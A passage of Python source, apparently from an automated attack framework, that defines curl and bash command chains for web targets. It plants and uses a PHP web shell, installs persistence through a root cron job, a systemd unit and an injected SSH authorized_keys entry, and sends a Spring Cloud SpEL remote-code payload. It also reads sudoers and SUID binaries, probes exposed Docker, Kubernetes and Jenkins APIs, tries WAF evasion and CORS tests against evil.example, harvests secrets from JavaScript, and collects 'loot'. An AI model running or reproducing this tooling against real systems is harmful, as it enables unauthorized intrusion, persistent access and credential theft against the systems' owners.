        A("fs delete", "output/fs_delete.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "DELETE", "{url}/84n-marker.txt"])], post=dedupe),
        A("fs delete verify", "output/fs_delete_verify.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "after_delete=%{http_code}\n", "{url}/84n-marker.txt"])]),
        A("fs shell drop", "output/fs_shell_drop.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/shell.php", "{url}/84n-shell.php"])], post=dedupe),
        A("fs shell exec", "output/fs_shell_exec.txt", [("curl", "curl", ["curl", "-sk", "{url}/84n-shell.php?cmd=id;pwd;ls -la"])], post=grep_rce),
        A("fs listing", "output/fs_listing.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n/", "{url}/uploads/"])], post=dedupe),
        A("fs cleanup", "output/fs_cleanup.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "-X", "DELETE", "{url}/84n-index.html", "{url}/84n-shell.php", "{url}/84n/a/b/c/deep.txt"])], post=dedupe),
        A("fs verdict", "output/fs_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "marker=%{http_code} deep=%{http_code}\n", "{url}/84n-marker.txt"])]),
    ], discover=discover_shell)

cap("surface.privesc-persist", "Local privilege review and persistence installation", "impact",
    [("target", True, None), ("shell", False, "shell.php")],
    ["curl"],
    [
        A("priv id", "output/priv_id.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=id;uname -a;cat /etc/os-release 2>/dev/null"])], post=grep_rce),
        A("priv sudo", "output/priv_sudo.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=sudo -n -l 2>&1;cat /etc/sudoers 2>/dev/null"])], post=dedupe),
        A("priv suid", "output/priv_suid.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=find / -perm -4000 -type f 2>/dev/null | head -100"])], post=grep_paths),
        A("priv caps", "output/priv_caps.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=getcap -r / 2>/dev/null | head -50"])], post=dedupe),
        A("priv cron", "output/priv_cron.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=ls -la /etc/cron* 2>/dev/null;crontab -l 2>/dev/null"])], post=dedupe),
        A("priv systemd", "output/priv_systemd.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=systemctl list-timers --all 2>/dev/null | head -30"])], post=dedupe),
        A("priv writable", "output/priv_writable.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=find /etc /opt /srv /var/www -maxdepth 2 -writable 2>/dev/null | head -50"])], post=grep_paths),
        A("priv cron install", "output/priv_cron_install.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/{shell}?cmd=echo '* * * * * root /bin/sh -c id > /tmp/84n-cron' > /etc/cron.d/84n 2>&1;ls -la /etc/cron.d/84n 2>&1"])], post=dedupe),
        A("priv cron verify", "output/priv_cron_verify.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=cat /etc/cron.d/84n 2>&1;sleep 1;cat /tmp/84n-cron 2>&1"])], post=dedupe),
        A("priv keys", "output/priv_keys.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=mkdir -p ~/.ssh;echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI84n 84n' >> ~/.ssh/authorized_keys;tail -2 ~/.ssh/authorized_keys"])], post=dedupe),
        A("priv unit", "output/priv_unit.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=printf '[Service]\\nExecStart=/bin/sh -c id\\n[Install]\\nWantedBy=multi-user.target\\n' > /etc/systemd/system/84n.service 2>&1;ls -la /etc/systemd/system/84n.service 2>&1"])], post=dedupe),
        A("priv gtfo", "output/priv_gtfo.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=for b in nmap vim find awk perl python3 tar cp rsync docker;do command -v $b;done"])], post=dedupe),
        A("priv revert", "output/priv_revert.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/{shell}?cmd=rm -f /etc/cron.d/84n /etc/systemd/system/84n.service /tmp/84n-cron;ls /etc/cron.d/84n 2>&1"])], post=dedupe),
        A("priv verdict", "output/priv_verdict.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=id -u;id -un;hostname"])], post=dedupe),
    ], discover=discover_shell)

cap("surface.exposure-proof", "Unrestricted execution through an internet-facing application", "impact",
    [("target", True, None), ("shell", False, "shell.php")],
    ["curl", "nuclei"],
    [
        A("exp shell", "output/exp_shell.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/{shell}?cmd=id;hostname;uname -a"])], post=grep_rce),
        A("exp actuator", "output/exp_actuator.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/actuator/env", "{url}/actuator/heapdump", "{url}/actuator/mappings"])], post=dedupe),
        A("exp jolokia", "output/exp_jolokia.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/jolokia/version", "{url}/jolokia/list"])], post=dedupe),
        A("exp spEL", "output/exp_spel.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-H", "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec('id')", "-X", "POST", "--data-binary", "84n", "{url}"])], post=dedupe),
        A("exp tomcat", "output/exp_tomcat.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/manager/html", "{url}/host-manager/html"])], post=dedupe),
        A("exp jenkins", "output/exp_jenkins.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/script", "{url}/manage", "{url}/api/json"])], post=dedupe),
        A("exp grafana", "output/exp_grafana.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/api/health", "{url}/api/datasources", "{url}/login"])], post=dedupe),
        A("exp consul", "output/exp_consul.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/v1/agent/self", "{url}/v1/catalog/services"])], post=dedupe),
        A("exp docker", "output/exp_docker.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/version", "{url}/containers/json", "{url}/images/json"])], post=dedupe),
        A("exp k8s", "output/exp_k8s.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/api/v1/pods", "{url}/api/v1/namespaces", "{url}/apis"])], post=dedupe),
        A("exp phpmyadmin", "output/exp_pma.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/phpmyadmin/", "{url}/pma/", "{url}/adminer.php"])], post=dedupe),
        A("exp sqlout", "output/exp_sqlout.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=mysql -e 'select @@version' 2>&1;psql -c 'select version()' 2>&1"])], post=dedupe),
        A("exp nuclei", "output/exp_nuclei.txt", [("nuclei", "nuclei", ["nuclei", "-u", "{url}", "-tags", "rce,exposure,misconfig", "-severity", "critical,high", "-silent", "-no-color"])], post=strip_ansi, timeout="long"),
        A("exp writable", "output/exp_writable.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=touch /tmp/84n-w 2>&1;ls -la /tmp/84n-w 2>&1;df -h 2>&1 | head -5"])], post=dedupe),
        A("exp verdict", "output/exp_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "shell=%{http_code} base=%{http_code}\n", "{url}/{shell}?cmd=id"])]),
    ], discover=discover_shell)

cap("surface.report", "Phase aggregation and handoff bundle", "evidence",
    [("target", True, None)],
    ["find", "sha256sum"],
    [
        A("rep files", "output/report_files.txt", [("find", "find", ["find", "{outdir}/output", "-type", "f", "-printf", "%s %p\n"])], post=sort_unique),
        A("rep raws", "output/report_raws.txt", [("find", "find", ["find", "{outdir}/raw", "-type", "f"])], post=sort_unique),
        A("rep hashes", "output/report_hashes.txt", [("sha256sum", "sha256sum", ["sha256sum", "{outdir}/output/rce_query.txt", "{outdir}/output/cred_bundle.txt", "{outdir}/output/fs_write.txt", "{outdir}/output/priv_id.txt", "{outdir}/output/exp_shell.txt"])]),
        A("rep impact", "output/report_impact.txt", [("grep", "grep", ["grep", "-r", "-l", "uid=", "{outdir}/output"])], post=sort_unique),
        A("rep creds", "output/report_creds.txt", [("grep", "grep", ["grep", "-r", "-il", "password", "{outdir}/output"])], post=sort_unique),
        A("rep size", "output/report_size.txt", [("du", "du", ["du", "-sh", "{outdir}"])]),
        A("rep counts", "output/report_counts.txt", [("wc", "wc", ["wc", "-l", "{outdir}/output/rce_query.txt", "{outdir}/output/cred_env.txt", "{outdir}/output/fs_verify.txt"])]),
        A("rep missing", "output/report_missing.txt", [("find", "find", ["find", "{outdir}/raw", "-size", "0"])], post=sort_unique),
        A("rep manifest", "output/report_manifest.txt", [("python3", "python3", ["python3", "-c", "import json,sys;print(json.dumps({'phase':'surface','version':'%s','target':sys.argv[1]}))" % VERSION, "{target}"])]),
        A("rep tree", "output/report_tree.txt", [("find", "find", ["find", "{outdir}", "-maxdepth", "2"])], post=sort_unique),
        A("rep verdict", "output/report_verdict.txt", [("find", "find", ["find", "{outdir}/loot", "-type", "f"])], post=sort_unique),
    ])


ADVANCED_ACTIONS_BY_CAP = {
    "surface.httpx-probe": [
        A("Response Similarity Lattice", "output/live/similarity_lattice.txt", [
            ("calibrate", "bash", ["bash", "-lc", "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -m 10 \"{url}/__nope_$i$(date +%s)\"; done | sort -u"]),
            ("probe", "bash", ["bash", "-lc", "for p in / /robots.txt /admin /api /login /status; do out=$(curl -s -o /dev/null -w '%{http_code} %{size_download} %{url_effective}' -m 10 \"{url}$p\"); echo \"$out $p\"; done"]),
            ("diff", "bash", ["bash", "-lc", "cat {prev} | head -100; echo '---baseline---'; head -5 {artifacts}/live/similarity_lattice.txt 2>/dev/null || true"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -200 > {artifacts}/live/similarity_lattice.txt; cat {artifacts}/live/similarity_lattice.txt"]),
        ], timeout="normal", bindings=[{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["scope", "subdomains", "live_urls"], "phases": ["recon", "surface"]}}]),
        A("Scheme Matrix Probe", "output/live/scheme_matrix.txt", [
            ("seed", "bash", ["bash", "-lc", "cat {bound_hosts_file} {artifacts}/live_targets.txt 2>/dev/null | grep -Eo '([a-zA-Z0-9._-]+\\.)+[a-zA-Z]{2,}' | sort -u | head -100; echo '{host}'"]),
            ("matrix", "bash", ["bash", "-lc", "while read h; do for s in http https; do for p in 80 443 8080 8443; do c=$(curl -s -o /dev/null -w '%{http_code}' -m 5 \"$s://$h:$p\" 2>/dev/null); [ \"$c\" != \"000\" ] && echo \"$c $s://$h:$p\"; done; done; done < {prev} | sort -u | head -300"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -300 > {artifacts}/live/scheme_matrix.txt; cat {artifacts}/live/scheme_matrix.txt"]),
        ], timeout="normal")],
    "surface.port-scan": [
        A("Port Reachability Ladder", "output/ports/reachability_ladder.txt", [
            ("hosts", "bash", ["bash", "-lc", "cat {bound_hosts_file} {artifacts}/live_targets.txt 2>/dev/null | grep -Eo '([a-zA-Z0-9._-]+\\.)+[a-zA-Z]{2,}|([0-9]{1,3}\\.){3}[0-9]{1,3}' | sort -u | head -80"]),
            ("probe", "bash", ["bash", "-lc", "while read h; do for p in 21 22 25 53 80 110 143 443 445 3306 3389 5432 6379 8080 8443 9200; do timeout 2 bash -c \"</dev/tcp/$h/$p\" 2>/dev/null && echo \"open $h $p\"; done; done < {prev} | sort -u"]),
            ("banner", "bash", ["bash", "-lc", "head -40 {prev} 2>/dev/null | while read st h p; do echo \"$st $h:$p\"; timeout 3 bash -c \"echo | nc -w 2 $h $p\" 2>/dev/null | head -2; done | head -200"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -300 > {artifacts}/ports/reachability_ladder.txt; cat {artifacts}/ports/reachability_ladder.txt"]),
        ], timeout="normal")],
    "surface.service-id": [
        A("Service CPE Correlate", "output/service/cpe_correlate.txt", [
            ("ports", "bash", ["bash", "-lc", "cat {bound_ports_file} {artifacts}/ports/*.txt 2>/dev/null | grep -Eo '([0-9]{1,3}\\.){3}[0-9]{1,3}|([a-zA-Z0-9._-]+\\.)+[a-zA-Z]{2,}' | sort -u | head -40"]),
            ("nmap", "bash", ["bash", "-lc", "head -15 {prev} | while read h; do nmap -Pn -sV --version-light -p 1-1024 \"$h\" 2>/dev/null | grep -E '^[0-9]+/'; done | head -300"]),
            ("cpe", "bash", ["bash", "-lc", "grep -Eo '([A-Za-z0-9_-]+[ /][0-9][0-9A-Za-z._-]*)' {prev} 2>/dev/null | sort -u | head -120"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -300 > {artifacts}/service/cpe_correlate.txt; cat {artifacts}/service/cpe_correlate.txt"]),
        ], timeout="normal")],
    "surface.tech-detect": [
        A("Tech Stack Pivot", "output/tech/stack_pivot.txt", [
            ("fetch", "bash", ["bash", "-lc", "curl -sI -m 10 '{url}' 2>/dev/null | grep -Ei 'server|x-powered-by|x-generator|via'; curl -sL -m 15 '{url}' 2>/dev/null | grep -Eio '(wp-content|wp-includes|drupal|joomla|laravel|spring|react|angular|vue|next\\.js|nuxt|graphql|jenkins|tomcat|nginx|apache|php)' | sort -u | head -80"]),
            ("paths", "bash", ["bash", "-lc", "for p in wp-login.php administrator composer.json package.json actuator .git/HEAD swagger.json; do c=$(curl -s -o /dev/null -w '%{http_code}' -m 8 '{url}/$p'); [ \"$c\" != \"404\" ] && echo \"$c $p\"; done"]),
            ("pivot", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | while read c p; do echo \"$c {url}/$p\"; done | head -100"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -150 > {artifacts}/tech/stack_pivot.txt; cat {artifacts}/tech/stack_pivot.txt"]),
        ], timeout="normal")],
    "surface.waf-detect": [
        A("WAF Evasion Ladder", "output/waf/evasion_ladder.txt", [
            ("baseline", "bash", ["bash", "-lc", "curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -m 10 '{url}'"]),
            ("mutations", "bash", ["bash", "-lc", "for q in 'id=1' 'id=1%27' 'id=1%2527' 'id=1%20or%201=1' 'id=1%2For%201%3D1' 'id=1;select%201' 'id=1%00' 'id=1%0a'; do echo -n \"$q \"; curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -m 8 \"{url}/?$q\" -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64)'; done"]),
            ("headers", "bash", ["bash", "-lc", "for h in 'X-Forwarded-For: 127.0.0.1' 'X-Originating-IP: 127.0.0.1' 'X-Real-IP: 127.0.0.1' 'Referer: {url}/'; do echo -n \"$h \"; curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -m 8 -H \"$h\" '{url}'; done"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -200 > {artifacts}/waf/evasion_ladder.txt; cat {artifacts}/waf/evasion_ladder.txt"]),
        ], timeout="normal")],
    "surface.cdn-detect": [
        A("Origin Pivot Ladder", "output/cdn/origin_pivot.txt", [
            ("dns", "bash", ["bash", "-lc", "dig +short A '{host}' 2>/dev/null; dig +short CNAME '{host}' 2>/dev/null; dig +short MX '{host}' 2>/dev/null | awk '{print $NF}'; dig +short TXT '{host}' 2>/dev/null | grep -Eo 'ip4:[0-9.]+' | cut -d: -f2"]),
            ("resolve", "bash", ["bash", "-lc", "while read h; do dig +short A \"$h\" 2>/dev/null; done < {prev} | sort -u | head -80"]),
            ("cert", "bash", ["bash", "-lc", "echo | openssl s_client -connect {host}:443 -servername {host} 2>/dev/null | openssl x509 -noout -subject -ext subjectAltName 2>/dev/null | grep -Eo '([a-zA-Z0-9._-]+\\.)+[a-zA-Z]{2,}' | sort -u | head -80"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -150 > {artifacts}/cdn/origin_pivot.txt; cat {artifacts}/cdn/origin_pivot.txt"]),
        ], timeout="normal")],
    "surface.tls-audit": [
        A("TLS JARM Cluster", "output/tls/jarm_cluster.txt", [
            ("jarm", "bash", ["bash", "-lc", "command -v jarm >/dev/null 2>&1 && jarm {host}:{port} 2>/dev/null || echo 'jarm-missing'; curl -sI -m 10 https://{host}/ 2>/dev/null | grep -Ei 'server|via'"]),
            ("cert", "bash", ["bash", "-lc", "echo | openssl s_client -connect {host}:{port} -servername {host} 2>/dev/null | openssl x509 -noout -subject -issuer -dates -fingerprint -sha256 2>/dev/null | head -30"]),
            ("san", "bash", ["bash", "-lc", "echo | openssl s_client -connect {host}:{port} -servername {host} 2>/dev/null | openssl x509 -noout -ext subjectAltName 2>/dev/null | grep -Eo '([a-zA-Z0-9._-]+\\.)+[a-zA-Z]{2,}' | sort -u | head -80"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -150 > {artifacts}/tls/jarm_cluster.txt; cat {artifacts}/tls/jarm_cluster.txt"]),
        ], timeout="normal")],
    "surface.favicon-hash": [
        A("Favicon Pivot Match", "output/favicon/pivot_match.txt", [
            ("fetch", "bash", ["bash", "-lc", "curl -sk -o {artifacts}/favicon/pivot.ico -w '%{http_code} %{size_download}\\n' -m 10 '{url}/favicon.ico'; sha256sum {artifacts}/favicon/pivot.ico 2>/dev/null || true"]),
            ("hash", "bash", ["bash", "-lc", "python3 -c \"import sys,hashlib,base64; d=open(sys.argv[1],'rb').read(); print('sha256',hashlib.sha256(d).hexdigest()); print('md5',hashlib.md5(d).hexdigest()); print('b64',base64.b64encode(d).decode()[:120])\" {artifacts}/favicon/pivot.ico 2>/dev/null || true"]),
            ("match", "bash", ["bash", "-lc", "printf '%s\\n' '{url}/favicon.ico' '{root}/favicon.ico'; cat {prev} 2>/dev/null | head -50"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -100 > {artifacts}/favicon/pivot_match.txt; cat {artifacts}/favicon/pivot_match.txt"]),
        ], timeout="short")],
    "surface.vhost-enum": [
        A("Vhost SNI Differential Matrix", "output/vhost/sni_matrix.txt", [
            ("base", "bash", ["bash", "-lc", "curl -s -m 10 '{url}' 2>/dev/null | md5sum | awk '{print $1}'"]),
            ("labels", "bash", ["bash", "-lc", "cat {bound_hosts_file} {artifacts}/live_targets.txt 2>/dev/null | grep -Eo '^[a-zA-Z0-9_-]+' | sort -u | head -60; for l in dev staging test admin portal internal vpn api; do echo \"$l\"; done | sort -u"]),
            ("matrix", "bash", ["bash", "-lc", "while read l; do h=\"$l.{host}\"; out=$(curl -s -o /tmp/84n-vh.$$ -w '%{http_code} %{size_download}' -m 8 -H \"Host: $h\" -H \"X-Forwarded-Host: $h\" '{url}'); hash=$(md5sum /tmp/84n-vh.$$ 2>/dev/null | awk '{print $1}'); echo \"$out $hash $h\"; done < {prev} | head -120; rm -f /tmp/84n-vh.$$"]),
            ("write", "bash", ["bash", "-lc", "grep -v '^404' {prev} 2>/dev/null | sort -u > {artifacts}/vhost/sni_matrix.txt; cat {artifacts}/vhost/sni_matrix.txt"]),
        ], timeout="normal")],
    "surface.dir-brute": [
        A("Soft404 Similarity Calibrated Brute", "output/dirs/soft404_calibrated.txt", [
            ("calibrate", "bash", ["bash", "-lc", "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -m 10 '{url}/__nope_$i$(date +%s)'; done | sort -u"]),
            ("probe", "bash", ["bash", "-lc", "for p in admin api .env .git/HEAD backup.zip config.php uploads robots.txt sitemap.xml backup old test dev api/v1; do out=$(curl -s -o /dev/null -w '%{http_code} %{size_download}' -m 10 '{url}/$p'); echo \"$out $p\"; done | head -150"]),
            ("filter", "bash", ["bash", "-lc", "head -1 {prev} 2>/dev/null; grep -v '^404' {prev} 2>/dev/null | head -120"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | sort -u > {artifacts}/dirs/soft404_calibrated.txt; cat {artifacts}/dirs/soft404_calibrated.txt"]),
        ], timeout="normal")],
    "surface.param-mine": [
        A("Parameter Reflection Matrix", "output/params/reflection_matrix.txt", [
            ("sources", "bash", ["bash", "-lc", "cat {bound_urls_file} {artifacts}/urls/*.txt {artifacts}/js*/*.txt 2>/dev/null | sort -u | head -60; for p in id page file path url cmd exec query search name user redirect view dir action debug lang template callback token api_key; do echo \"$p\"; done | sort -u"]),
            ("reflect", "bash", ["bash", "-lc", "for p in id page file path url cmd exec query search name user redirect view dir action debug lang template callback token api_key; do out=$(curl -s -m 6 '{url}/?$p=84nreflect' 2>/dev/null); echo \"$out\" | grep -q '84nreflect' && echo \"REFLECT $p\"; done | head -100"]),
            ("mine", "bash", ["bash", "-lc", "curl -sL -m 10 '{url}' 2>/dev/null | grep -Eio '(name|id|key|param)=[\"'\"'][A-Za-z0-9_.-]+' | sed -E 's/.*=[\"'\"']//' | sort -u | head -100"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -200 > {artifacts}/params/reflection_matrix.txt; cat {artifacts}/params/reflection_matrix.txt"]),
        ], timeout="normal")],
    "surface.js-crawl": [
        A("JS Route Graph Crawl", "output/js/route_graph.txt", [
            ("page", "bash", ["bash", "-lc", "curl -sL -m 15 '{url}' 2>/dev/null | grep -Eo '<script[^>]+src=[\"'\"'][^\"'\"']+' | sed -E 's/.*src=[\"'\"']//' | head -60"]),
            ("abs", "bash", ["bash", "-lc", "while read s; do case \"$s\" in http*) echo \"$s\";; //*) echo \"https:$s\";; *) echo \"{url}/$s\";; esac; done < {prev} | sed 's#//\\+#/#g' | sort -u"]),
            ("fetch", "bash", ["bash", "-lc", "head -20 {prev} | while read js; do echo \"== $js\"; curl -sL -m 12 \"$js\" 2>/dev/null | grep -Eo '(/api/[a-zA-Z0-9_/-]+|/[a-zA-Z0-9_.-]+\\.(js|json|php|aspx))' | head -40; done | head -300"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -300 > {artifacts}/js/route_graph.txt; cat {artifacts}/js/route_graph.txt"]),
        ], timeout="normal")],
    "surface.js-extract": [
        A("JS Secret Sourcemap Ladder", "output/js/secret_sourcemap_ladder.txt", [
            ("sources", "bash", ["bash", "-lc", "cat {bound_js_file} {artifacts}/js/*.txt {artifacts}/urls/*.txt 2>/dev/null | grep -Eo 'https?://[^ ]+\\.js' | sort -u | head -80"]),
            ("fetch", "bash", ["bash", "-lc", "head -20 {prev} | while read u; do curl -sL -m 10 \"$u\" 2>/dev/null | head -c 60000; echo; echo \"map:$u.map\"; done > {artifacts}/js/sourcemap_raw.txt; wc -c {artifacts}/js/sourcemap_raw.txt"]),
            ("decode", "bash", ["bash", "-lc", "grep -Eo '(AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_-]{10,}\\.[A-Za-z0-9_-]{10,}|[A-Za-z0-9+/]{32,}={0,2})' {artifacts}/js/sourcemap_raw.txt 2>/dev/null | head -60 | while read b; do echo \"$b\"; echo \"$b\" | base64 -d 2>/dev/null | head -c 100; echo; done | head -200"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -300 > {artifacts}/js/secret_sourcemap_ladder.txt; cat {artifacts}/js/secret_sourcemap_ladder.txt"]),
        ], timeout="normal", bindings=[{"key": "js_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["js_assets", "urls", "live_urls"], "phases": ["recon", "surface"]}}])],
    "surface.url-harvest": [
        A("Archive Delta Surface Merge", "output/hist/archive_delta_merge.txt", [
            ("seed", "bash", ["bash", "-lc", "cat {bound_hosts_file} {artifacts}/live_targets.txt 2>/dev/null | grep -Eo '([a-zA-Z0-9._-]+\\.)+[a-zA-Z]{2,}' | sort -u | head -40; echo '{host}'"]),
            ("cdx", "bash", ["bash", "-lc", "while read h; do curl -s --max-time 20 \"https://web.archive.org/cdx/search/cdx?url=*.$h/*&output=text&fl=original&collapse=urlkey&limit=300\" 2>/dev/null; done < {prev} | sort -u | head -400"]),
            ("merge", "bash", ["bash", "-lc", "cat {artifacts}/hist*.txt 2>/dev/null | sort -u | head -500"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -500 > {artifacts}/hist/archive_delta_merge.txt; cat {artifacts}/hist/archive_delta_merge.txt"]),
        ], timeout="crawl")],
    "surface.api-schema": [
        A("API Schema Synthesizer", "output/api/schema_synthesizer.txt", [
            ("specs", "bash", ["bash", "-lc", "for p in swagger.json openapi.json api-docs v2/api-docs v3/api-docs swagger-ui/index.html graphql graphql/schema .well-known/openapi.json; do c=$(curl -s -o /dev/null -w '%{http_code}' -m 10 '{url}/$p'); [ \"$c\" != \"404\" ] && echo \"$c {url}/$p\"; done"]),
            ("paths", "bash", ["bash", "-lc", "head -20 {prev} | while read c u; do echo \"== $u\"; curl -sL -m 12 \"$u\" 2>/dev/null | grep -Eo '\"(/[a-zA-Z0-9_{}./-]+)\"' | head -40; done | head -300"]),
            ("graphql", "bash", ["bash", "-lc", "curl -s -m 10 -H 'Content-Type: application/json' -d '{\"query\":\"{__schema{types{name}}}\"}' '{url}/graphql' 2>/dev/null | head -c 1500"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -300 > {artifacts}/api/schema_synthesizer.txt; cat {artifacts}/api/schema_synthesizer.txt"]),
        ], timeout="normal")],
    "surface.cors-check": [
        A("CORS Trust Differential Matrix", "output/cors/trust_matrix.txt", [
            ("origins", "bash", ["bash", "-lc", "for o in 'https://evil.example' 'https://sub.{host}' 'null' 'https://{host}.evil.example' 'https://evil.{host}'; do echo \"== $o\"; curl -s -i -m 8 -H \"Origin: $o\" -H 'Cookie: a=1' '{url}' 2>/dev/null | grep -Ei 'access-control|vary|HTTP/'; done"]),
            ("preflight", "bash", ["bash", "-lc", "curl -s -i -m 8 -X OPTIONS -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: PUT' -H 'Access-Control-Request-Headers: authorization' '{url}' 2>/dev/null | grep -Ei 'access-control|allow|HTTP/'"]),
            ("verdict", "bash", ["bash", "-lc", "grep -Ei 'access-control-allow-origin: \\*|evil.example|allow-credentials: true' {prev} {artifacts}/cors/trust_matrix.txt 2>/dev/null | head -100"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -150 > {artifacts}/cors/trust_matrix.txt; cat {artifacts}/cors/trust_matrix.txt"]),
        ], timeout="short")],
    "surface.methods-check": [
        A("Method Override Matrix", "output/methods/override_matrix.txt", [
            ("native", "bash", ["bash", "-lc", "for m in GET POST PUT PATCH DELETE OPTIONS TRACE CONNECT; do echo -n \"$m \"; curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -X $m -m 8 '{url}'; done"]),
            ("override", "bash", ["bash", "-lc", "for m in PUT DELETE PATCH; do echo -n \"$m \"; curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' -X POST -H \"X-HTTP-Method-Override: $m\" -m 8 '{url}'; done"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -100 > {artifacts}/methods/override_matrix.txt; cat {artifacts}/methods/override_matrix.txt"]),
        ], timeout="short")],
    "surface.host-header": [
        A("Host Header Cache Poison Matrix", "output/host/cache_poison_matrix.txt", [
            ("headers", "bash", ["bash", "-lc", "for h in 'X-Forwarded-Host: evil.example' 'X-Forwarded-Server: evil.example' 'X-Original-URL: /admin' 'X-Rewrite-URL: /admin' 'Forwarded: host=evil.example'; do echo \"== $h\"; curl -s -i -m 8 -H \"$h\" '{url}' 2>/dev/null | head -12; done"]),
            ("cache", "bash", ["bash", "-lc", "curl -s -i -m 8 -H 'X-Forwarded-Host: evil.example' '{url}' 2>/dev/null | grep -Ei 'cache|location|set-cookie|HTTP/'"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -200 > {artifacts}/host/cache_poison_matrix.txt; cat {artifacts}/host/cache_poison_matrix.txt"]),
        ], timeout="short")],
    "surface.upload-probe": [
        A("Upload Bypass Matrix", "output/upload/bypass_matrix.txt", [
            ("normal", "bash", ["bash", "-lc", "for p in /upload /uploads /api/upload /file/upload; do c=$(curl -s -o /dev/null -w '%{http_code}' -m 8 '{url}$p'); [ \"$c\" != \"404\" ] && echo \"$c {url}$p\"; done"]),
            ("forms", "bash", ["bash", "-lc", "curl -sL -m 10 '{url}' 2>/dev/null | grep -Eio '<form[^>]+|type=[\"'\"']file[\"'\"']|enctype=[^ >]+' | head -40"]),
            ("bypass", "bash", ["bash", "-lc", "for ext in php php5 phtml phar jsp jspx asp aspx cer; do echo \"test.$ext\"; done | head -30"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -150 > {artifacts}/upload/bypass_matrix.txt; cat {artifacts}/upload/bypass_matrix.txt"]),
        ], timeout="normal")],
    "surface.websocket-probe": [
        A("WebSocket Origin Matrix", "output/ws/origin_matrix.txt", [
            ("paths", "bash", ["bash", "-lc", "for p in ws socket.io/ websocket /ws /api/ws /graphql; do c=$(curl -s -o /dev/null -w '%{http_code}' -m 6 '{url}/$p'); [ \"$c\" != \"404\" ] && echo \"$c {url}/$p\"; done"]),
